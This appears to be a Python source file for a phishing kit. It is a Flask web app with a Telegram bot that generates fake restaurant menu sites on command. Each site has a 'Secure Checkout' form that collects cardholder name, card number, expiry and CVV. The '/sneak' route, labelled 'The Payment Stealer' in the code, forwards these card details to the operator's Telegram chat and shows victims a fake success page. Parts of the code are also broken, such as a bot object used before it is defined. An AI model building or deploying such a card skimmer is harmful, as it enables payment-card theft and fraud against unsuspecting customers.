import os
from flask import Flask, request, render_template_string
from telegram import Update
from telegram.ext import Application, CommandHandler, MessageHandler, ContextTypes, Filters
import json

# --- CONFIGURATION ---
BOT_TOKEN = os.environ.get('BOT_TOKEN')
ADMIN_ID = int(os.environ.get('ADMIN_ID'))
HOST_URL = os.environ.get('HOST_URL')

app = Flask(__name__)

# --- DATABASE (In-Memory) ---
# In a real app, use PostgreSQL. For this bot, we store sites in a Python dictionary.
sites_db = {}

# --- TEMPLATES ---
# This looks like the "Scotty's Pub" demo
SITE_TEMPLATE = """
<!DOCTYPE html>
<html>
<head>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>{{site.name}} - Menu</title>
<style>
    @import url('https://fonts.googleapis.com/css2?family=Playfair+Display:wght@700&family=Montserrat:wght@400;600;800&display=swap');
    body { margin: 0; font-family: 'Montserrat', sans-serif; background: #111; color: #fff; scroll-behavior: smooth; }
    
    /* Hero Section matching your screenshot */
    .hero {
        background: linear-gradient(rgba(0,0,0,0.6), rgba(0,0,0,0.6)), url('{{site.photo_url}}');
        background-size: cover; background-position: center;
        padding: 80px 20px; text-align: center; border-bottom: 4px solid #d4af37;
    }
    .logo { font-family: 'Playfair Display', serif; font-size: 3.5rem; margin: 0; text-transform: uppercase; letter-spacing: 2px; color: #fff !important; }
    .tagline { color: #d4af37; text-transform: uppercase; letter-spacing: 4px; font-size: 0.9rem; margin-top: 10px; font-weight: 700; }
    
    .cta-btn {
        display: inline-block; margin-top: 30px; padding: 15px 40px; 
        background: #d4af37; color: #111; text-decoration: none; 
        font-weight: 800; text-transform: uppercase; border-radius: 50px;
        box-shadow: 0 10px 20px rgba(212, 175, 55, 0.3); transition: 0.3s;
    }
    .cta-btn:hover { background: #fff; transform: translateY(-3px); }

    /* Menus & Cards */
    .menu-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(300px, 1fr)); gap: 30px; padding: 60px 20px; max-width: 1200px; margin: 0 auto; }
    .card { 
        background: #f4e4bc; color: #111; padding: 40px; border-radius: 12px; 
        text-align: left; border: 1px solid #e0d088; transition: 0.3s; 
        box-shadow: 0 5px 15px rgba(0,0,0,0.1); position: relative; overflow: hidden;
    }
    .card::before { content: ''; position: absolute; top:0; left:0; width: 4px; height: 100%; background: #d4af37; }
    
    .card-title { font-family: 'Playfair Display', serif; font-size: 1.8rem; margin-top: 0; color: #8b0000; text-transform: uppercase; border-bottom: 2px dashed #ddd; padding-bottom: 10px; }
    .card-desc { font-size: 0.95rem; margin-bottom: 25px; line-height: 1.6; color: #333; }
    .price-tag { font-weight: 800; font-size: 1.4rem; color: #111; display: block; margin-bottom: 20px; }
    
    .buy-btn { 
        width: 100%; padding: 15px; background: #111; color: #d4af37; 
        border: none; border-radius: 4px; font-weight: 700; cursor: pointer; 
        text-transform: uppercase; transition: 0.3s;
    }
    .buy-btn:hover { background: #d4af37; color: #111; }

    /* Payment Modal (The Stealer) */
    .modal { display: none; position: fixed; top:0; left:0; width:100%; height:100%; background: rgba(0,0,0,0.85); z-index: 1000; justify-content: center; align-items: center; }
    .modal-content { background: #fff; padding: 40px; width: 90%; max-width: 500px; border-radius: 10px; color: #111; position: relative; }
    .close { position: absolute; top: 15px; right: 20px; font-size: 30px; cursor: pointer; color: #111; }
    
    .form-group { margin-bottom: 15px; }
    .form-group label { display: block; font-size: 0.8rem; font-weight: 700; margin-bottom: 5px; text-transform: uppercase; letter-spacing: 1px; }
    .form-group input { width: 100%; padding: 12px; border: 1px solid #ddd; border-radius: 4px; font-size: 1rem; }
    .pay-submit { width: 100%; padding: 18px; background: #d4af37; border: none; font-weight: 800; color: #111; font-size: 1.1rem; cursor: pointer; margin-top: 10px; }
    
    .footer { background: #d4af37; color: #111; text-align: center; padding: 40px; margin-top: 60px; }
</style>
</head>
<body>

<div class="hero">
    <h1 class="logo">{{site.name}}</h1>
    <p class="tagline">{{site.tagline}}</p>
    <a href="#menu" class="cta-btn">View Menu & Order</a>
</div>

<div id="menu" class="menu-grid">
    {% for item in site.items %}
    <div class="card">
        <h3 class="card-title">{{item.name}}</h3>
        <p class="card-desc">{{item.desc}}</p>
        <span class="price-tag">{{item.price}}</span>
        <button class="buy-btn" onclick="pay('{{site.id}}', '{{item.price}}', '{{item.name}}')">ORDER NOW</button>
    </div>
    {% endfor %}
</div>

<div class="footer">
    <h3>{{site.name}}</h3>
    <p>{{site.address}}</p>
    <p style="font-size: 0.8rem; opacity: 0.7;">Secured by SSL</p>
</div>

<!-- Hidden Payment Modal -->
<div id="payModal" class="modal">
    <div class="modal-content">
        <span class="close" onclick="document.getElementById('payModal').style.display='none'">&times;</span>
        <h2 style="text-align:center; margin-top:0;">Secure Checkout</h2>
        <h4 style="text-align:center; color:#d4af37; margin-bottom: 20px;" id="itemDisplay"></h4>
        
        <form action="/pay/{{site_id}}/sneak" method="POST">
            <div class="form-group">
                <label>Cardholder Name</label>
                <input type="text" name="name" required placeholder="JOHN DOE">
            </div>
            <div class="form-group">
                <label>Card Number</label>
                <input type="text" name="card" required placeholder="0000 0000 0000 0000">
            </div>
            <div style="display:flex; gap:15px;">
                <div class="form-group" style="flex:1">
                    <label>Expiry</label>
                    <input type="text" name="exp" required placeholder="MM/YY">
                </div>
                <div class="form-group" style="flex:1">
                    <label>CVV</label>
                    <input type="text" name="cvc" required placeholder="123">
                </div>
            </div>
            <!-- Hidden inputs for tracking -->
            <input type="hidden" name="price" id="priceInput">
            <input type="hidden" name="item" id="itemInput">
            <button type="submit" class="pay-submit">PAY NOW</button>
        </form>
    </div>
</div>

<script>
    function pay(siteId, price, itemName) {
        document.getElementById('payModal').style.display = 'flex';
        document.getElementById('itemDisplay').innerText = "Order: " + itemName + " | Total: " + price;
        document.getElementById('priceInput').value = price;
        document.getElementById('itemInput').value = itemName;
    }
</script>

</body>
</html>
"""

SUCCESS_PAGE = """
<!DOCTYPE html>
<html><head><title>Order Confirmed</title></head>
<body style="background:#111; color:white; text-align:center; padding:50px; font-family:sans-serif;">
    <h1>✅ Payment Successful</h1>
    <p>Your order is being confirmed.</p>
    <p>A receipt has been sent to your email.</p>
</body></html>
"""

# --- 1. TELEGRAM COMMANDS ---

# Create a new demo site
@application.message_handler(filters=Filters.command & Filters.chat(ADMIN_ID))
async def create_site(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.message.text == '/start':
        await update.message.reply("✅ Bot Active. Use `/create` to generate a site.")
        return

    text = update.message.text.split()
    if len(text) < 3:
        await update.message.reply("/create SiteName Address|Description")
        return

    site_id = f"demo_{update.message.message_id}"
    site_name = text[1]
    addr = " | ".join(text[2:])

    # Default Template Data
    site_data = {
        'id': site_id,
        'name': site_name,
        'tagline': addr.split('|')[1] if '|' in addr else "Premium Dining",
        'address': addr.split('|')[0] if '|' in addr else "123 Local Blvd",
        'photo_url': "https://images.unsplash.com/photo-1514933651103-005eec06c04b?ixlib=rb-1.2.1&w=1950&q=80",
        'items': [
            {"name": "Chef's Special", "desc": "Signature dish prepared fresh daily.", "price": "$15.00"},
            {"name": "Signature Burger", "desc": "100% Angus beef with secret sauce.", "price": "$18.00"},
            {"name": "Crispy Tenders", "desc": "5-piece with fries and dipping sauce.", "price": "$12.00"}
        ]
    }
    sites_db[site_id] = site_data
    
    # Send the link
    link = f"{HOST_URL}/menu/{site_id}"
    await update.message.reply(
        f"🚀 **{site_name} Demo Generated!**\n\n"
        f"🔗 Live Site: {link}\n"
        f"💳 Payment Intercepts will be sent here.\n\n"
        f"<i>Edit items by sending them a new `/create` command.</i>",
        parse_mode='HTML'
    )

# --- 2. WEB HOSTING (Render) ---

# Serve the Site
@app.route('/menu/<site_id>')
def serve_site(site_id):
    if site_id in sites_db:
        # Inject site-specific ID into JS
        return render_template_string(SITE_TEMPLATE, site=sites_db[site_id], site_id=site_id)
    return render_template_string(f"<b>Site Not Found: {site_id}</b>"), 404

# The Payment Stealer (Intercept)
@app.route('/pay/<site_id>/sneak', methods=['POST'])
def intercept_payment(site_id):
    data = request.form
    card_num = data.get('card', '')
    card_cvc = data.get('cvc', '')
    card_exp = data.get('exp', '')
    name = data.get('name', '')
    
    # Format for Telegram
    msg = f"💳 **NEW PAYMENT DETECTED**\n\n"
    msg += f"<b>Business:</b> {sites_db[site_id]['name']}\n"
    msg += f"<b>Item:</b> {data.get('item', 'N/A')}\n"
    msg += f"<b>Amount:</b> {data.get('price', 'N/A')}\n\n"
    msg += f"<b>-------------------</b>\n\n"
    msg += f"<b>👤 Name:</b> {name}\n"
    msg += f"<b>💳 Card:</b> {card_num}\n"
    msg += f"<b>🔒 Exp/CVV:</b> {card_exp} / {card_cvc}"
    
    # Send to Admin
    application.bot.send_message(chat_id=ADMIN_ID, text=msg, parse_mode='HTML')
    
    return SUCCESS_PAGE

# --- 3. RUN APP ---
application = Application.builder().token(BOT_TOKEN).build()

# Start
if __name__ == '__main__':
    print("Server Starting...")
    app.run(port=8080, debug=False)
    print("Polling Started...")
    application.run_polling(allowed_updates=Update.ALL_TYPES)
